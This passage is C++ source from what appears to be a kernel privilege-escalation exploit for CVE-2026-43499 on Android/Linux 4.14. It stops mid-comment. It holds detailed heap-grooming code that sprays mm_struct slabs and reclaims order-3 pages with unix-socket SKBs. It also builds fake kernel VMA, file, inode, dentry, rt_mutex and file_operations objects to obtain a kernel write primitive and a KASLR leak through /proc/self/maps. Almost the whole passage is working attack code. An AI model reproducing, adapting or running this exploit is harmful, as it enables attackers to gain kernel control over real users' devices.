/*
 * Non-perf 4.14 CVE-2026-43499 write primitive and KASLR leak.
 *
 * KASLR leak (app context): a helper child process uses the PI write primitive
 * to replace its own mm->mmap with a pair of fake VMAs whose files expose
 * mm->binfmt through the /proc/self/maps device field (two 32-bit halves).
 * The helper never exits (its mmap is intentionally corrupted); the parent
 * derives image_base from the leaked binfmt pointer, then installs the fake
 * fops channel from its own intact address space.
 */

#include "route/select_stack_write.h"

#include "common.h"
#include "kernelsnitch/kernelsnitch.h"
#include "race/threads.hpp"
#include "route/sigreturn/sigreturn_state.h"
#include "session/exploit_session.hpp"
#include "session/runtime_config.h"
#include "support/native_resource.hpp"

#include <sys/select.h>
#include <sys/socket.h>
#include <sys/timerfd.h>
#include <sys/wait.h>

#include <dirent.h>
#include <signal.h>
#include <sys/resource.h>

#include <algorithm>
#include <array>
#include <cerrno>
#include <cstring>
#include <memory>
#include <vector>

using namespace lsprivilege;

namespace {
    using namespace lsprivilege::kernel;

    constexpr size_t kOrder3Size = ORDER3_SIZE;
    constexpr size_t kMmLimit = MM_STRUCT_SZ;

    /* Fake read-path objects live between the normal lock slot and fake_task,
     * then every pair slot starts at 0x4000.  All offsets are user-buffer
     * offsets; the kernel address of slot X is page_base - SKB_DATA_DELTA + X. */
    constexpr size_t kFakeVma1Off = 0x2300;
    constexpr size_t kFakeVma2Off = 0x23c0;
    constexpr size_t kFakeFile1Off = 0x2480;
    constexpr size_t kFakeFile2Off = 0x2580;
    constexpr size_t kFakeInode1Off = 0x2680;
    constexpr size_t kFakeInode2Off = 0x2700;
    constexpr size_t kFakeMountOff = 0x2800;
    constexpr size_t kFakeDentry1Off = 0x2900;
    constexpr size_t kFakeDentry2Off = 0x2a00;
    constexpr size_t kFakeRootDentryOff = 0x2b00;
    constexpr size_t kStaticNameOff = 0x2c00;
    constexpr size_t kPairBaseOff = 0x4000;
    constexpr size_t kPairStride = 0x100;
    constexpr size_t kMaxPairs = 48;
    /* 896-byte mm_struct slabs use SLUB cpu_partial=13 objects.  With only
     * the original 6 spray slabs there were roughly 15 full->partial slab
     * transitions, which can miss the per-CPU drain window when CPU4 already
     * holds partial slabs.  Sixteen spray plus eight prepare slabs give
     * ~26 transitions, enough to guarantee a drain that includes the target
     * slab before the leak memfd is closed. */
    constexpr size_t kSpraySlabs = 16;
    /* Reclaim order-3 pages from the buddy allocator.  First exhaust the
     * existing order-3+ free blocks *before* freeing the target slab, so the
     * target page cannot merge with a free buddy and lands at the head of the
     * order-3 list.  Then free the target and allocate a small post-free burst
     * of identical payload SKBs to capture it deterministically. */
    constexpr size_t kReclaimPrefillMsgsTarget = 2048;
    constexpr size_t kReclaimMsgsTarget = 256;
    constexpr size_t kReclaimSocketPairs = 32;
    /* A 0x8e80-byte unix stream message is split into exactly one skb with a
     * 3712-byte kmalloc-4k linear head and a single order-3 frag
     * (UNIX_SKB_FRAGS_SZ is 0x8000 here).  Keeping the message at this size
     * avoids the second skb's order-2/order-1/order-0 fragments: when a freed
     * target slab has coalesced to a higher buddy order, those lower-order
     * allocations can split and steal the target order-3 page before the next
     * order-3 payload send, leaving stale mm_struct contents in the page. */
    constexpr size_t kReclaimMessageBytes = SKB_DATA_DELTA + 0x8000;
    static_assert(kPairBaseOff + (kMaxPairs - 1) * kPairStride + 0x90 <=
                          kReclaimMessageBytes,
                  "fake waiter payload must fit in one order-3 frag");

    constexpr uint64_t kMapMagic1 = 0x1111222233334444ULL;
    constexpr uint64_t kMapMagic2 = 0x5555666677778888ULL;

    enum class PageMode { Normal, Leak };

    struct HeapState final {
        std::vector<pid_t> prepare_children;
        std::vector<int32_t> prepare_memfds;
        std::vector<pid_t> spray_children;
        std::vector<int32_t> spray_memfds;
        std::vector<pid_t> pre_children;
        std::vector<int32_t> pre_memfds;
        std::vector<pid_t> post_children;
        std::vector<int32_t> post_memfds;
        int32_t leak_memfd = -1;
        int32_t reclaim_fd[2] = {-1, -1};
        std::vector<int32_t> pool_fds;
        std::vector<int32_t> reclaim_senders;
        uintptr_t page_base = 0;
        uintptr_t payload_base = 0;
        uintptr_t fake_lock = 0;
        uintptr_t fake_w0 = 0;
        uintptr_t fake_task = 0;
        uintptr_t fake_fops = 0;
        uintptr_t mm_addr = 0;
        uintptr_t fake_inode = 0;
        uintptr_t fake_vma = 0;
        uintptr_t pair_base = 0;
        int32_t next_pair = 0;
        bool active = false;
    };

    HeapState g_heap;
    uintptr_t g_leak_owner_mm = 0;
    int32_t g_leak_start_read = -1;
    int32_t g_leak_start_write = -1;
    int32_t g_leak_gate_read = -1;
    int32_t g_leak_gate_write = -1;
    lsprivilege::kernelsnitch::kernelsnitch_shared_state *g_ks_for_child = nullptr;

    void install_exit_thread_handler();
    void terminate_extra_threads();

    struct PendingSelect final {
        uintptr_t target = 0;
        uintptr_t value = 0;
        uintptr_t fake_lock = 0;
        uintptr_t fake_w0 = 0;
        uintptr_t fake_task = 0;
    };
    PendingSelect g_pending;

    struct LeakIpc final {
        int32_t ok = 0;
        uintptr_t image_base = 0;
        uintptr_t mm_hint = 0;
    };

    inline void put64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    inline void put32(unsigned char *p, size_t off, uint32_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    int32_t main_cpu() {
        return config::runtime_config_snapshot().main_cpu;
    }

    int32_t consumer_cpu() {
        return config::runtime_config_snapshot().consumer_cpu;
    }

    pid_t clone_worker_child() {
        /* Share the parent's files/fs tables: these placeholders never open or
         * close descriptors, and avoiding dup_fd() keeps each clone fast and
         * non-sleeping while the target mm_struct slab is being filled. */
        const pid_t child = static_cast<pid_t>(
            SYSCHK(syscall(SYS_clone, SIGCHLD | CLONE_FILES | CLONE_FS,
                           nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
            if (getppid() == 1) _exit(0);
            /* Exit on any CPU so a batch of pinned mm objects can be reaped
             * in parallel without ever blocking the parent on CPU4. */
            cpu_set_t all;
            CPU_ZERO(&all);
            const long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
            for (long c = 0; c < ncpu && c < CPU_SETSIZE; c++) CPU_SET(static_cast<int>(c), &all);
            (void) sched_setaffinity(0, sizeof(all), &all);
            for (;;) pause();
        }
        return child;
    }

    pid_t clone_leak_child() {
        const pid_t child = static_cast<pid_t>(
            SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            if (g_leak_start_write >= 0) close(g_leak_start_write);
            if (g_leak_gate_write >= 0) close(g_leak_gate_write);
            if (g_leak_start_read >= 0) {
                char c = 0;
                while (read(g_leak_start_read, &c, 1) < 0 && errno == EINTR) {
                }
                close(g_leak_start_read);
            }
            if (g_ks_for_child) {
                /* Unblock SIGUSR2 before collision discovery spawns its
                 * detached pthreads so they inherit the signal mask needed by
                 * terminate_extra_threads(). */
                install_exit_thread_handler();
                lsprivilege::kernelsnitch::context_find_collisions(g_ks_for_child);
                /* Collision discovery leaves ~1024 detached pthreads asleep on
                 * futexes.  Kill and join them here so the child's mm_users
                 * drops to zero on this CPU when it exits; otherwise siblings
                 * linger and the pinned mm_struct is freed asynchronously on a
                 * different CPU, so the target slab is not discarded on the
                 * drained CPU and the order-3 reclaim misses it. */
                terminate_extra_threads();
            }
            if (g_leak_gate_read >= 0) {
                char c = 0;
                while (read(g_leak_gate_read, &c, 1) < 0 && errno == EINTR) {
                }
                close(g_leak_gate_read);
            }
            _exit(0);
        }
        return child;
    }

    int32_t open_proc_mem(pid_t child) {
        char path[64];
        snprintf(path, sizeof(path), "/proc/%d/mem", child);
        return static_cast<int32_t>(SYSCHK(open(path, O_RDONLY | O_CLOEXEC)));
    }

    void kill_and_reap(pid_t child) {
        if (child <= 0) return;
        if (kill(child, SIGKILL) != 0 && errno != ESRCH) {
            return;
        }
        for (;;) {
            const pid_t w = waitpid(child, nullptr, 0);
            if (w >= 0) return;
            if (errno != EINTR) return;
        }
    }

    /* Wait for a SIGKILLed child to become a zombie without reaping it.
     * Keeping the task_struct/sighand/signal objects alive pins their
     * order-3 slab pages, including any page that shares the target slab's
     * order-3 buddy, until the reclaim burst has captured the target page. */
    void wait_for_zombie_noreap(pid_t child) {
        if (child <= 0) return;
        for (;;) {
            siginfo_t info{};
            if (waitid(P_PID, static_cast<id_t>(child), &info,
                       WEXITED | WNOWAIT) == 0) {
                return;
            }
            if (errno != EINTR) return;
        }
    }

    /* Reap without sleeping on the main CPU.  The exiting children are
     * unpinned and finish __mmput on other CPUs in parallel; busy polling
     * keeps CPU4 free of background mm_struct allocations that would otherwise
     * land in the target slab while it is being filled. */
    void kill_and_reap_spin(pid_t child) {
        if (child <= 0) return;
        (void) kill(child, SIGKILL);
        for (;;) {
            const pid_t w = waitpid(child, nullptr, WNOHANG);
            if (w == child) return;
            if (w < 0 && errno != EINTR) return;
#if defined(__aarch64__)
            __asm__ volatile("yield" ::: "memory");
#endif
        }
    }

    /* Android's phantom-process killer allows only 32 unmanaged child
     * processes per app and can even kill Termux's sshd.  Keep at most eight
     * children alive at once: clone a batch, pin every mm_struct with
     * /proc/<pid>/mem (the memfd holds mm_count), then reap the batch. */
    void allocate_pinned_memfds(size_t count, std::vector<int32_t> &fds) {
        fds.assign(count, -1);
        constexpr size_t kBatch = 8;
        size_t done = 0;
        while (done < count) {
            const size_t n = std::min(kBatch, count - done);
            pid_t pids[kBatch]{};
            int32_t opened[kBatch]{};
            for (size_t i = 0; i < n; i++) {
                pids[i] = clone_worker_child();
                opened[i] = open_proc_mem(pids[i]);
            }
            for (size_t i = 0; i < n; i++) {
                kill_and_reap_spin(pids[i]);
                fds[done + i] = opened[i];
            }
            done += n;
        }
    }

    void close_memfds(std::vector<int32_t> &fds) {
        for (int32_t &fd : fds) {
            if (fd >= 0) {
                close(fd);
                fd = -1;
            }
        }
    }

    void reap_children(std::vector<pid_t> &pids) {
        for (pid_t &pid : pids) {
            if (pid > 0) {
                kill_and_reap(pid);
                pid = 0;
            }
        }
    }

    void cleanup_heap_state(bool close_page) {
        close_memfds(g_heap.prepare_memfds);
        close_memfds(g_heap.spray_memfds);
        close_memfds(g_heap.pre_memfds);
        close_memfds(g_heap.post_memfds);
        if (g_heap.leak_memfd >= 0) {
            close(g_heap.leak_memfd);
            g_heap.leak_memfd = -1;
        }
        reap_children(g_heap.prepare_children);
        reap_children(g_heap.spray_children);
        reap_children(g_heap.pre_children);
        reap_children(g_heap.post_children);
        std::vector<pid_t>().swap(g_heap.prepare_children);
        std::vector<int32_t>().swap(g_heap.prepare_memfds);
        std::vector<pid_t>().swap(g_heap.spray_children);
        std::vector<int32_t>().swap(g_heap.spray_memfds);
        std::vector<pid_t>().swap(g_heap.pre_children);
        std::vector<int32_t>().swap(g_heap.pre_memfds);
        std::vector<pid_t>().swap(g_heap.post_children);
        std::vector<int32_t>().swap(g_heap.post_memfds);
        for (int32_t fd : g_heap.pool_fds) {
            if (fd >= 0) close(fd);
        }
        g_heap.pool_fds.clear();
        g_heap.reclaim_senders.clear();
        if (close_page) {
            for (int32_t i = 0; i < 2; i++) {
                if (g_heap.reclaim_fd[i] >= 0) {
                    close(g_heap.reclaim_fd[i]);
                    g_heap.reclaim_fd[i] = -1;
                }
            }
            g_heap.active = false;
            g_heap.page_base = 0;
        }
    }

    int32_t make_pool_socketpair() {
        int32_t sv[2] = {-1, -1};
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) return -1;
        int32_t sndbuf = 4 << 20;
        (void) setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        for (int32_t i = 0; i < 2; i++) {
            const int32_t fl = fcntl(sv[i], F_GETFL, 0);
            if (fl >= 0) (void) fcntl(sv[i], F_SETFL, fl | O_NONBLOCK);
            g_heap.pool_fds.push_back(sv[i]);
        }
        return sv[0];
    }

    /* Pre-allocate partially-free kmalloc-4k slabs and keep half of their SKB
     * head objects pinned.  Each reclaim send needs one 4K linear head;
     * without this warm-up that cache could allocate fresh order-3 slabs from
     * the buddy allocator during the reclaim burst and steal the target page. */
    size_t warm_skb_header_caches(unsigned char *scratch) {
        auto warm_group = [&](size_t bytes, size_t rounds, size_t per_socket) -> size_t {
            std::array<int32_t, 8> senders{};
            std::array<int32_t, 8> receivers{};
            std::array<bool, 8> active{};
            active.fill(true);
            for (size_t i = 0; i < senders.size(); i++) {
                int32_t sv[2] = {-1, -1};
                if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) return 0;
                int32_t sndbuf = 4 << 20;
                (void) setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
                for (int32_t j = 0; j < 2; j++) {
                    const int32_t fl = fcntl(sv[j], F_GETFL, 0);
                    if (fl >= 0) (void) fcntl(sv[j], F_SETFL, fl | O_NONBLOCK);
                    g_heap.pool_fds.push_back(sv[j]);
                }
                senders[i] = sv[0];
                receivers[i] = sv[1];
            }
            struct iovec iov {.iov_base = scratch, .iov_len = bytes};
            struct msghdr msg {};
            msg.msg_iov = &iov;
            msg.msg_iovlen = 1;
            for (size_t r = 0; r < rounds; r++) {
                bool any = false;
                /* Fill with the kept (not drained) peers first.  This pins even
                 * a pre-existing partially-filled slab: its first new objects
                 * come from receivers 4..7 and survive the drain below. */
                for (size_t n = 0; n < senders.size(); n++) {
                    const size_t i = (n + senders.size() / 2) % senders.size();
                    if (!active[i]) continue;
                    for (size_t k = 0; k < per_socket; k++) {
                        const ssize_t sent = sendmsg(senders[i], &msg, MSG_DONTWAIT);
                        if (sent <= 0) {
                            active[i] = false;
                            break;
                        }
                        any = true;
                    }
                }
                if (!any) break;
            }
            /* Drain the first four peers: their head objects are released,
             * while the other four sockets keep every slab partially pinned. */
            unsigned char drain[4096];
            size_t drained_bytes = 0;
            for (size_t i = 0; i < receivers.size() / 2; i++) {
                for (;;) {
                    const ssize_t n = recv(receivers[i], drain, sizeof(drain), MSG_DONTWAIT);
                    if (n <= 0) break;
                    drained_bytes += static_cast<size_t>(n);
                }
            }
            return bytes ? drained_bytes / bytes : 0;
        };
        /* 4K SKB linear heads: one object per socket per round keeps each
         * 8-object slab pinned by half the peers.  Run this AFTER the prefill
         * burst while leak_memfd still pins the target slab: freeing the target
         * page and then allocating a fresh kmalloc-4k slab for the first
         * post-free message's linear head would let that slab allocation steal
         * the target page before the frag allocation.  Four drained receivers
         * leave 1600 free head objects, far more than the 256 post-free
         * messages (the remaining active receivers keep every slab pinned). */
        return warm_group(3712, 400, 1);
    }

    void create_reclaim_pool() {
        g_heap.reclaim_senders.clear();
        for (size_t i = 0; i < kReclaimSocketPairs; i++) {
            const int32_t s = make_pool_socketpair();
            if (s >= 0) g_heap.reclaim_senders.push_back(s);
        }
    }

    void exit_thread_handler(int) {
        syscall(SYS_exit, 0);
        __builtin_unreachable();
    }

    /* Install the raw per-thread exit handler and unblock SIGUSR2 in the
     * calling thread.  Any pthreads created afterwards inherit the unblocked
     * mask; installing or unblocking only after they exist leaves them sleeping
     * through tgkill() and defeats terminate_extra_threads(). */
    void install_exit_thread_handler() {
        struct sigaction sa {};
        sa.sa_handler = exit_thread_handler;
        sigemptyset(&sa.sa_mask);
        sa.sa_flags = 0;
        (void) sigaction(SIGUSR2, &sa, nullptr);
        sigset_t set;
        sigemptyset(&set);
        sigaddset(&set, SIGUSR2);
        (void) pthread_sigmask(SIG_UNBLOCK, &set, nullptr);
    }

    /* KernelSnitch collision discovery creates ~1024 detached pthreads that
     * remain asleep on futexes after context_destroy().  The parked leak child
     * must not retain them, or every run leaks a thousand kernel stacks.  Send
     * each sibling a signal whose handler performs the raw per-thread exit
     * syscall, then wait for /proc/self/task to shrink to the caller. */
    void terminate_extra_threads() {
        install_exit_thread_handler();
        /* Use the raw syscall: clone_leak_child uses raw clone(SIGCHLD), so
         * bionic's cached getpid() still holds the parent's PID in this child. */
        const pid_t pid = static_cast<pid_t>(syscall(SYS_getpid));
        const long self = static_cast<long>(syscall(SYS_gettid));
        int last_remaining = 0;
        for (int round = 0; round < 500; round++) {
            DIR *dir = opendir("/proc/self/task");
            if (!dir) break;
            int remaining = 0;
            struct dirent *ent = nullptr;
            while ((ent = readdir(dir)) != nullptr) {
                char *end = nullptr;
                const long tid = strtol(ent->d_name, &end, 10);
                if (end == ent->d_name || tid <= 0 || tid == self) continue;
                remaining++;
                (void) syscall(SYS_tgkill, pid, static_cast<int32_t>(tid), SIGUSR2);
            }
            closedir(dir);
            last_remaining = remaining;
            if (remaining == 0) break;
            usleep(10000);
        }
        if (last_remaining != 0) {
            pr_warning("[select-spray] terminate_extra_threads remaining=%d\n",
                       last_remaining);
        }
    }

    /* The parked leak child has an intentionally corrupted mm->mmap and must
     * never exit, but it should not hold the caller's stdio/session pipes open.
     * Keep only the sockets that pin the fake payload page, close everything
     * else, then park with no stdio. */
    void close_parked_leak_child_fds() {
        struct rlimit rl {};
        rlim_t max_fd = 4096;
        if (getrlimit(RLIMIT_NOFILE, &rl) == 0 && rl.rlim_max != RLIM_INFINITY)
            max_fd = rl.rlim_max;
        if (max_fd > 65536) max_fd = 65536;
        std::vector<unsigned char> keep(static_cast<size_t>(max_fd) + 1, 0);
        auto mark = [&](int32_t fd) {
            if (fd >= 0 && static_cast<rlim_t>(fd) < max_fd)
                keep[static_cast<size_t>(fd)] = 1;
        };
        mark(g_heap.reclaim_fd[0]);
        mark(g_heap.reclaim_fd[1]);
        for (int32_t fd : g_heap.pool_fds) mark(fd);
        for (int32_t fd : g_heap.reclaim_senders) mark(fd);
        for (rlim_t fd = 0; fd < max_fd; fd++) {
            if (!keep[static_cast<size_t>(fd)]) close(static_cast<int32_t>(fd));
        }
    }

    void fill_lock_waiter(unsigned char *skb, size_t lock_off, size_t w0_off,
                          uintptr_t payload_base) {
        const uintptr_t lock = payload_base + lock_off;
        const uintptr_t w0 = payload_base + w0_off;
        put32(skb, lock_off + 0x00, 0);
        put64(skb, lock_off + 0x08, w0);
        put64(skb, lock_off + 0x10, w0);
        put64(skb, lock_off + 0x18, 0);
        put64(skb, w0_off + 0x00, 1);
        put64(skb, w0_off + 0x08, 0);
        put64(skb, w0_off + 0x10, 0);
        put64(skb, w0_off + 0x18, w0 + 0x18);
        put64(skb, w0_off + 0x20, 0);
        put64(skb, w0_off + 0x28, 0);
        put64(skb, w0_off + 0x30, 0);
        put64(skb, w0_off + 0x38, lock);
        put32(skb, w0_off + 0x40, static_cast<uint32_t>(FAKE_LOCK_TOP_WAITER_PRIO));
        put64(skb, w0_off + 0x48, 0);
    }

    void fill_fake_task(unsigned char *skb) {
        put32(skb, FAKE_TASK_OFF + static_cast<size_t>(FAKE_TASK_USAGE_OFF), 0x100);
        put32(skb, FAKE_TASK_OFF + static_cast<size_t>(FAKE_TASK_PRIO_OFF),
              static_cast<uint32_t>(FAKE_TASK_PRIO));
        put32(skb, FAKE_TASK_OFF + static_cast<size_t>(FAKE_TASK_NORMAL_PRIO_OFF),
              static_cast<uint32_t>(FAKE_TASK_PRIO));
        put32(skb, FAKE_TASK_OFF + static_cast<size_t>(FAKE_TASK_PI_LOCK_OFF), 0);
        put64(skb, FAKE_TASK_OFF + static_cast<size_t>(FAKE_TASK_PI_WAITERS_OFF), 0);
        put64(skb, FAKE_TASK_OFF + static_cast<size_t>(FAKE_TASK_PI_WAITERS_OFF) + 8, 0);
        put64(skb, FAKE_TASK_OFF + static_cast<size_t>(FAKE_TASK_TASK_GROUP_OFF),
              profile::slide_root_task_group());
        put64(skb, FAKE_TASK_OFF + static_cast<size_t>(FAKE_TASK_PI_TOP_TASK_OFF),
              profile::slide_init_task());
        put64(skb, FAKE_TASK_OFF + static_cast<size_t>(FAKE_TASK_PI_BLOCKED_ON_OFF), 0);
    }

    void fill_fake_path(unsigned char *skb, uintptr_t payload_base,
                        uintptr_t fake_file, uintptr_t fake_inode,
                        size_t dentry_off, size_t file_off, size_t inode_off,
                        uint64_t magic_start, uintptr_t vm_next) {
        const uintptr_t fake_mount = payload_base + kFakeMountOff;
        const uintptr_t fake_vfsmount = fake_mount + 0x20;
        const uintptr_t fake_root = payload_base + kFakeRootDentryOff;
        const uintptr_t fake_dentry = payload_base + dentry_off;
        const uintptr_t fake_vma = payload_base + (magic_start == kMapMagic1
                ? kFakeVma1Off : kFakeVma2Off);

        /* Fake VMA: vm_file + valid addresses only; the initial PI write's
         * parent-side relink clobbers vm_end with mm_addr, which is harmless. */
        put64(skb, (size_t)(fake_vma - payload_base) + 0x00, magic_start);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x08, 0x2222333344445555ULL);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x10, vm_next);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x18, 0);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x40, g_leak_owner_mm);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x50, 0x5); /* r-xp */
        put64(skb, (size_t)(fake_vma - payload_base) + 0x90, 0);
        put64(skb, (size_t)(fake_vma - payload_base) + 0x98, 0);
        put64(skb, (size_t)(fake_vma - payload_base) + 0xa0, fake_file);
        put64(skb, (size_t)(fake_vma - payload_base) + 0xa8, 0);

        /* Fake file: f_path and f_inode. */
        put64(skb, file_off + 0x10, fake_vfsmount);
        put64(skb, file_off + 0x18, fake_dentry);
        put64(skb, file_off + 0x20, fake_inode);
        put64(skb, file_off + 0x28, 0);
        put64(skb, file_off + 0x38, 0x1000);

        /* Fake inode: only i_sb/i_ino are read by show_map_vma. */
        const uint64_t binfmt_addr = static_cast<uint64_t>(g_leak_owner_mm) + MM_BINFMT_OFF;
        const uint64_t word_addr = binfmt_addr + (magic_start == kMapMagic1 ? 0 : 4);
        put64(skb, inode_off + 0x28, word_addr - 0x10);
        put64(skb, inode_off + 0x40, 0);

        /* Fake dentry A + its root parent B; static path string "x". */
        put64(skb, dentry_off + 0x10, 1); /* d_hash.pprev nonzero: hashed */
        put64(skb, dentry_off + 0x18, fake_root);
        put32(skb, dentry_off + 0x20, 0);
        put32(skb, dentry_off + 0x24, 1);
        put64(skb, dentry_off + 0x28, payload_base + kStaticNameOff);
        put64(skb, dentry_off + 0x30, 0);
        put64(skb, dentry_off + 0x60, 0);
        put64(skb, dentry_off + 0x68, 0);

        /* Shared fake mount + root dentry. */
        put64(skb, kFakeMountOff + 0x10, fake_mount);
        put64(skb, kFakeMountOff + 0x18, 0);
        put64(skb, kFakeMountOff + 0x20, fake_root);
        put64(skb, kFakeMountOff + 0x28, 0);
        put64(skb, kFakeMountOff + 0x30, 0);
        put64(skb, kFakeMountOff + 0xe8, 0);
        put64(skb, kFakeRootDentryOff + 0x10, 1);
        put64(skb, kFakeRootDentryOff + 0x18, fake_root);
        put64(skb, kFakeRootDentryOff + 0x60, 0);
        skb[kStaticNameOff] = 'x';
        skb[kStaticNameOff + 1] = 0;
    }

    bool build_payload(unsigned char *skb, uintptr_t page_base,
                       const profile::SigreturnLayout &layout,
                       uintptr_t image_base, PageMode mode,
                       uintptr_t fixed_value, bool value_from_fops,
                       uintptr_t *value_out) {
        const uintptr_t payload_base =
                page_base - static_cast<uintptr_t>(SKB_DATA_DELTA);
        memset(skb, 0, SKB_SEND_SIZE);
        fill_fake_task(skb);

        if (mode == PageMode::Leak) {
            g_heap.payload_base = payload_base;
            for (size_t i = 0; i < kMaxPairs; i++) {
                const size_t poff = kPairBaseOff + i * kPairStride;
                fill_lock_waiter(skb, poff, poff + 0x40, payload_base);
            }
            const uintptr_t vma1 = payload_base + kFakeVma1Off;
            const uintptr_t vma2 = payload_base + kFakeVma2Off;
            const uintptr_t file1 = payload_base + kFakeFile1Off;
            const uintptr_t file2 = payload_base + kFakeFile2Off;
            const uintptr_t inode1 = payload_base + kFakeInode1Off;
            const uintptr_t inode2 = payload_base + kFakeInode2Off;
            fill_fake_path(skb, payload_base, file1, inode1,
                           kFakeDentry1Off, kFakeFile1Off, kFakeInode1Off,
                           kMapMagic1, vma2);
            fill_fake_path(skb, payload_base, file2, inode2,
                           kFakeDentry2Off, kFakeFile2Off, kFakeInode2Off,
                           kMapMagic2, 0);
            g_heap.fake_vma = vma1;
            g_heap.fake_inode = inode1;
            g_heap.pair_base = payload_base + kPairBaseOff;
            g_heap.next_pair = 1; /* pair 0 is used for the initial mmap write */
            g_heap.fake_lock = payload_base + kPairBaseOff;
            g_heap.fake_w0 = g_heap.fake_lock + 0x40;
            g_heap.fake_task = payload_base + FAKE_TASK_OFF;
            *value_out = vma1;
            return true;
        }

        fill_lock_waiter(skb, LOCK_OFF, W0_OFF, payload_base);
        const uintptr_t fake_lock = payload_base + LOCK_OFF;
        const uintptr_t fake_w0 = payload_base + W0_OFF;
        const uintptr_t fake_task = payload_base + FAKE_TASK_OFF;
        const uintptr_t fake_fops = payload_base + FOPS_OFF;
        const uintptr_t value = value_from_fops ? fake_fops : fixed_value;

        if (value_from_fops) {
            if (!image_base || !layout.configfs_read_off || !layout.configfs_write_off ||
                !layout.ashmem_ioctl_off || !layout.ashmem_compat_ioctl_off ||
                !layout.ashmem_mmap_off || !layout.ashmem_open_off ||
                !layout.ashmem_release_off || !layout.noop_llseek_off) {
                return false;
            }
            auto text = [image_base](uint64_t off) -> uint64_t {
                return static_cast<uint64_t>(image_base) + off;
            };
            put64(skb, FOPS_OFF + 0x00, 0);
            put64(skb, FOPS_OFF + 0x08, text(*layout.noop_llseek_off));
            put64(skb, FOPS_OFF + 0x10, text(*layout.configfs_read_off));
            put64(skb, FOPS_OFF + 0x18, text(*layout.configfs_write_off));
            put64(skb, FOPS_OFF + 0x48, text(*layout.ashmem_ioctl_off));
            put64(skb, FOPS_OFF + 0x50, text(*layout.ashmem_compat_ioctl_off));
            put64(skb, FOPS_OFF + 0x58, text(*layout.ashmem_mmap_off));
            put64(skb, FOPS_OFF + 0x60, text(*layout.ashmem_open_off));
            put64(skb, FOPS_OFF + 0x70, text(*layout.ashmem_release_off));
        }

        g_heap.payload_base = payload_base;
        g_heap.fake_lock = fake_lock;
        g_heap.fake_w0 = fake_w0;
        g_heap.fake_task = fake_task;
        g_heap.fake_fops = fake_fops;
        g_heap.fake_inode = 0;
        g_heap.fake_vma = 0;
        g_heap.pair_base = 0;
        g_heap.next_pair = 0;
        *value_out = value;
        return true;
    }

    uintptr_t prepare_kernel_page(PageMode mode, uintptr_t fixed_value,
                                  bool value_from_fops, bool include_fops,
                                  uintptr_t image_base, uintptr_t scan_hint,
                                  uintptr_t *value_out, uintptr_t *mm_out) {
        cleanup_heap_state(true);
        {
            struct rlimit rl {};
            int nice_value = -20;
            if (getrlimit(RLIMIT_NICE, &rl) == 0 && rl.rlim_cur != RLIM_INFINITY) {
                const long allowed = 20L - static_cast<long>(rl.rlim_cur);
                nice_value = static_cast<int>(allowed < -20 ? -20 : allowed);
            }
            errno = 0;
            if (setpriority(PRIO_PROCESS, 0, nice_value) != 0) {
                pr_warning("[select-spray] setpriority(%d) failed errno=%d\n",
                           nice_value, errno);
            }
        }

        struct timespec t_spray {};
        clock_gettime(CLOCK_MONOTONIC, &t_spray);
        auto elapsed_ms = [&t_spray]() -> long long {
            struct timespec now {};
            clock_gettime(CLOCK_MONOTONIC, &now);
            return static_cast<long long>(now.tv_sec - t_spray.tv_sec) * 1000LL +
                   static_cast<long long>(now.tv_nsec - t_spray.tv_nsec) / 1000000LL;
        };

        const size_t mm_objs_per_slab = kOrder3Size / kMmLimit;
        const size_t prepare_count = 8 * mm_objs_per_slab;
        const size_t spray_count = kSpraySlabs * mm_objs_per_slab;
        const size_t pre_count = mm_objs_per_slab - 1;
        const size_t post_count = mm_objs_per_slab;
        g_heap.prepare_children.assign(prepare_count, 0);
        g_heap.prepare_memfds.assign(prepare_count, -1);
        g_heap.spray_children.assign(spray_count, 0);
        g_heap.spray_memfds.assign(spray_count, -1);
        g_heap.pre_children.assign(pre_count, 0);
        g_heap.pre_memfds.assign(pre_count, -1);
        g_heap.post_children.assign(post_count, 0);
        g_heap.post_memfds.assign(post_count, -1);

        auto skb_buffer = std::make_unique<unsigned char[]>(SKB_SEND_SIZE);
        memset(skb_buffer.get(), 0x41, SKB_SEND_SIZE);

        allocate_pinned_memfds(prepare_count, g_heap.prepare_memfds);
        allocate_pinned_memfds(spray_count, g_heap.spray_memfds);

        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));
        if (cpu_count <= 0) cpu_count = 1;
        auto *ks = lsprivilege::kernelsnitch::context_init(
                kMmLimit, MM_ORDER, static_cast<size_t>(cpu_count),
                KERNELSNITCH_COLLISIONS, 0, static_cast<size_t>(main_cpu()));
        if (!ks) {
            cleanup_heap_state(true);
            return 0;
        }
        g_ks_for_child = ks;
        pr_info("[select-spray] mm spray + kernelsnitch ready (cpu=%d table=%zu collisions=%zu) +%lldms\n",
                cpu_count, ks->futex_hash_table_size, ks->collisions, elapsed_ms());

        int32_t start_gate[2] = {-1, -1};
        int32_t exit_gate[2] = {-1, -1};
        if (pipe(start_gate) != 0 || pipe(exit_gate) != 0) {
            if (start_gate[0] >= 0) close(start_gate[0]);
            if (start_gate[1] >= 0) close(start_gate[1]);
            if (exit_gate[0] >= 0) close(exit_gate[0]);
            if (exit_gate[1] >= 0) close(exit_gate[1]);
            cleanup_heap_state(true);
            lsprivilege::kernelsnitch::context_destroy(ks);
            g_ks_for_child = nullptr;
            return 0;
        }
        g_leak_start_read = start_gate[0];
        g_leak_start_write = start_gate[1];
        g_leak_gate_read = exit_gate[0];
        g_leak_gate_write = exit_gate[1];
        /* Fill the target slab with a single uninterrupted allocation burst.
         * 35 pre children, the leak child, and 36 post children cover any
         * 36-slot slab boundary around the leak child.  Opening memfds / reaping
